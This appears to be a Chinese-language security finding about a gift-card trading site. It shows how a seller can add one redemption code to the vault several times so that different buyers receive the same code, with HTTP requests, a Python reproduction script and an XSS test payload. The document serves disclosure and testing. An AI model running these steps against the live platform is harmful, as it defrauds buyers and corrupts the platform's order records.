# g2f2.com 发卡码池无唯一性约束 → 同一兑换码重复入池、多订单重复交付

## 0. 适用面与前置条件

- 目标形态：自研虚拟商品/礼品卡交易平台（Next.js + NextAuth + Prisma），卖家可自助建 listing 并维护卡池（vault）。
- 需要的会话：
  - `role=SELLER` 的有效会话 —— 写码池接口有归属校验，只能写**自己名下**的 listing（不需要 ADMIN，卖家自助注册即可）。
  - 至少一个、最好两个 `role=USER` 买家会话 —— 用于证明「不同 orderId / 不同买家拿到同一码」。
- 网络：直连源站。`curl -sk --noproxy '*'`，或 python `requests.Session()` + `trust_env=False`，UA 用正常桌面 Chrome。**不要走代理**（响应体形态会被改写，易造成假阴性）。
- 测试边界：只在自建测试 listing 上做；只读 `available/used/total` 计数，不读取真实 listing 的码内容；不 PATCH/DELETE 真实 listing。

## 1. 建测试 listing（SELLER）

```http
POST https://g2f2.com/api/listings
Cookie: __Secure-next-auth.session-token=<SELLER>
Content-Type: application/json

{"title":"TEST-VAULT-MARKER-44715 (do not buy)","description":"internal vault consistency test listing","price":0.001,"type":"SERVICE","gameId":"<GAME_ID>","quantity":3,"deliveryTime":"Instant","server":null,"region":"Global","platform":"Digital (Global)","images":"[]","tags":"[]"}
```

```
HTTP 201 {"listing":{"id":"cmw9p97v002e5of77rfrvve3u","price":0.001,"status":"ACTIVE","quantity":3,"sold":0,"sellerId":"..."}}
```

`quantity` 必须大于 1，否则后面第二单会因库存不足拿不到码，容易误判成"缺陷不成立"。

## 2. 核心判据一：同一串重复入池被计为多条记录

```http
POST https://g2f2.com/api/listings/{LISTING_ID}/codes
Cookie: <SELLER>
Content-Type: application/json

{"codes":["DUP-44715-D0001","DUP-44715-D0001"]}
```

```
HTTP 200 {"added":2,"vault":{"available":3,"used":5,"total":8}}
```

同一字符串被计为 **2 条独立池记录**（`added=2`）。再发一次：

```json
{"codes":["DUP-44715-D0001"]}
```
```
HTTP 200 {"added":1,"vault":{"available":4,"used":5,"total":9}}
```

累计 3 条同串记录。去重/唯一约束若存在，这里应返回 `added=0` 或 400。

## 3. 核心判据二：两个不同订单拿到同一码串

买家 A：

```http
POST https://g2f2.com/api/orders
Cookie: <BUYER_A>
Content-Type: application/json

{"items":[{"listingId":"{LISTING_ID}","quantity":1}],"paymentMethod":"WALLET"}
```
```
HTTP 201 {"order":{"id":"cmw9pdhpd02kfof779mvxzn35","status":"COMPLETED","paymentStatus":"PAID","total":0}}
```

```http
GET https://g2f2.com/api/orders/cmw9pdhpd02kfof779mvxzn35/delivery
Cookie: <BUYER_A>
```
```
HTTP 200 {"codes":["DUP-44715-D0001"],"isFirstView":true,"viewedAt":null}
```

买家 B（另一账号、另一个 orderId）：

```http
POST https://g2f2.com/api/orders
Cookie: <BUYER_B>
Content-Type: application/json

{"items":[{"listingId":"{LISTING_ID}","quantity":1}],"paymentMethod":"WALLET"}
```
```
HTTP 201 {"order":{"id":"cmw9pdhwd02kuof778lpt9u45","status":"COMPLETED","paymentStatus":"PAID","total":0}}
```

```http
GET https://g2f2.com/api/orders/cmw9pdhwd02kuof778lpt9u45/delivery
Cookie: <BUYER_B>
```
```
HTTP 200 {"codes":["DUP-44715-D0001"],"isFirstView":true,"viewedAt":null}   ← 与上一订单完全相同
```

## 4. 判据汇总

三条同时成立才判定成立：

1. `POST /api/listings/{id}/codes` 对重复串返回 `added = 重复条数`（按记录计数，不去重）；
2. 两个不同 `orderId`、不同买家会话的 `GET /api/orders/{id}/delivery` 返回**逐字节相同**的码串；
3. `GET /api/listings/{id}/codes` 的 `used` 按记录条数递增（例：`{"available":1,"used":8,"total":9}`），没有任何「同码已发出」互斥标记。

## 5. 参考复现脚本（python3 + requests，占位符换实测值）

```python
import requests

BASE = "https://g2f2.com"
SELLER = {"__Secure-next-auth.session-token": "<SELLER_TOKEN>"}
BUYER_A = {"__Secure-next-auth.session-token": "<BUYER_A_TOKEN>"}
BUYER_B = {"__Secure-next-auth.session-token": "<BUYER_B_TOKEN>"}

s = requests.Session()
s.trust_env = False                      # 避开系统代理
UA = {"User-Agent": "Mozilla/5.0 ... Chrome/131 Safari/537.36"}

LISTING = "<LISTING_ID>"
DUP = "DUP-<RUNID>-D0001"

# 0) 基线
print(s.get(f"{BASE}/api/listings/{LISTING}/codes", cookies=SELLER, headers=UA).text)

# 1) 同串塞两次 -> added 应为 2
r = s.post(f"{BASE}/api/listings/{LISTING}/codes", cookies=SELLER, headers=UA,
           json={"codes": [DUP, DUP]})
print("add2:", r.status_code, r.text)
assert r.json().get("added") == 2, "去重已生效，缺陷不成立"

# 2) 两个买家各下一单
def buy(cookie):
    r = s.post(f"{BASE}/api/orders", cookies=cookie, headers=UA,
               json={"items": [{"listingId": LISTING, "quantity": 1}],
                     "paymentMethod": "WALLET"})
    assert r.status_code == 201, r.text
    oid = r.json()["order"]["id"]
    d = s.get(f"{BASE}/api/orders/{oid}/delivery", cookies=cookie, headers=UA)
    return oid, d.json().get("codes")

oa, ca = buy(BUYER_A)
ob, cb = buy(BUYER_B)
print(oa, ca); print(ob, cb)
assert oa != ob and ca == cb and ca, "未复现重复交付"

# 3) 收尾：删测试 listing
print(s.delete(f"{BASE}/api/listings/{LISTING}", cookies=SELLER, headers=UA).text)
```

## 6. 常见失败原因（先排除再下结论）

| 现象 | 原因 |
|---|---|
| `POST /codes` 401/403 | 会话失效，或 listing 不属于当前 SELLER（归属校验是真实存在的） |
| `added` 恒为 1，重复串被吞 | 该环境已加去重/唯一约束 ⇒ 缺陷不成立（这是标准证伪条件） |
| 第二单 400 "Not enough stock" / "is out of stock" | listing `quantity` 或 vault `available` 不够，被误当成"分销成功"；先把 quantity 调到 ≥3 并确认 `available` ≥ 2 |
| 两个订单拿到不同码 | 分配器有唯一性去重或按批取码，缺陷不成立 |
| 走代理时响应体异常/被改写 | 必须 `--noproxy '*'` / `trust_env=False` 直连源站 |

## 7. 已并行证否的相邻假设（避免重复走）

- **并发竞态一码多单：不成立。** vault `available=2` 时 4 线程 Barrier 并发下单 → 201×2 分到两枚互异码 + 500×2；`available=1` 时 16 线程并发（两买家各 8）→ 201×1 + 400×15 "Not enough stock"，vault 归 0/5/5，**没有出现双 201 同码**。服务端扣减有并发保护，本缺陷的成因是**数据层缺少唯一约束**，不是竞态。
- **quantity > available 超发：不成立。** vault=2 时 quantity=5 → 400 `{"error":"Not enough stock for \"...\""}`；vault=1 时 quantity=2/5 → 400 "is out of stock"；quantity=-1/-5/0 → 400 "Invalid order items"；钱包与 vault 计数前后零变化。
- **交付正文渲染型 output encoding：不成立。** 把 vault 码写成 `<img src=x onerror=alert("dlv")>` 后 `/delivery` 原样返回该串，但 `/orders`、`/dashboard`、`/dashboard/orders`、`/orders/{id}` 四个页面 SSR HTML 中该串与实体编码形式均未出现 → 交付码只走 JSON 接口，不进页面渲染，不构成 XSS。
- **已 COMPLETED 订单不可回退。** `PATCH status=CANCELLED` → 400 "Cannot cancel this order"；REFUNDED/PENDING → 400 "Invalid status transition"。测试单不可撤销，务必用自建 listing 且如实记录。

## 8. 关联缺陷：展示库存与可发码量双计数不同步（同一入口，可一并报）

- vault `available=0` 时 `PATCH /api/listings/{id}` `quantity=10` → 200，回读 `quantity=10/status=ACTIVE`，并被公开 `GET /api/listings?status=ACTIVE` 收录（public view quantity=10）；但买家下单立即 400 `"... is out of stock. The seller must restock before this item can be purchased."`
- 反向：`POST /codes` 增加码会把 `status` 从 `PAUSED` 拉回 `ACTIVE` 且 `quantity` 同步为 `available`；`DELETE /codes` 使 `available` 归零则自动 `PAUSED` + `quantity=0`。
- 真实卡同构：66 个 vault 非空 listing 中绝大多数 `listing.quantity`（999/997/1000/512/213/164…）≠ vault `total`（50），仅 1 个 111==111；ACCOUNT/CURRENCY 类（qty=2 / qty=512）也各挂 50 枚码 → **展示库存与可发码量是两套互不校验的计数**。

## 9. 影响判定与定级

码池是平台唯一的交付数据源（`/delivery` 的正文逐字取自卖家写入的 vault 字符串），而写入侧对其不做任何唯一性校验：

1. 卖家把同一枚真实兑换码重复入池 → 多个买家各自拿到同一码，先兑者有效、其余全部失效，平台无任何"该码已发出"互斥与提示；
2. 纠纷/退款场景下平台无法凭自有数据判定"同一码发给了几人"，对账失真；
3. 若多卖家或多 listing 共用同一码串，跨 listing 也可重复交付（本单未跨 listing 验证）。

定 medium 的理由：需要 SELLER 会话才能写码池（同任务已实证卖家账号可被接管，链路可达），影响面是"同一码多发"造成的买家损失与数据完整性失真，不直接产生凭证外泄或越权读取。

## 10. 证伪条件

`POST /codes` 对重复串返回 `added=0`/400，或重复记录在分配时只被消费一次（第二单拿不到同一串），或同串记录在 `/delivery` 前被服务端判为不可用 —— 任一成立则本结论不成立。实测三者均未发生。

## 11. 清理

```http
DELETE https://g2f2.com/api/listings/{LISTING_ID}
Cookie: <SELLER>
```
```
HTTP 200 {"message":"Listing deleted"}   → 后续 GET 404，已从公开 ACTIVE 列表移除
```
测试中若有 listing 未及清理（预算/时间耗尽），需在后续工单补删。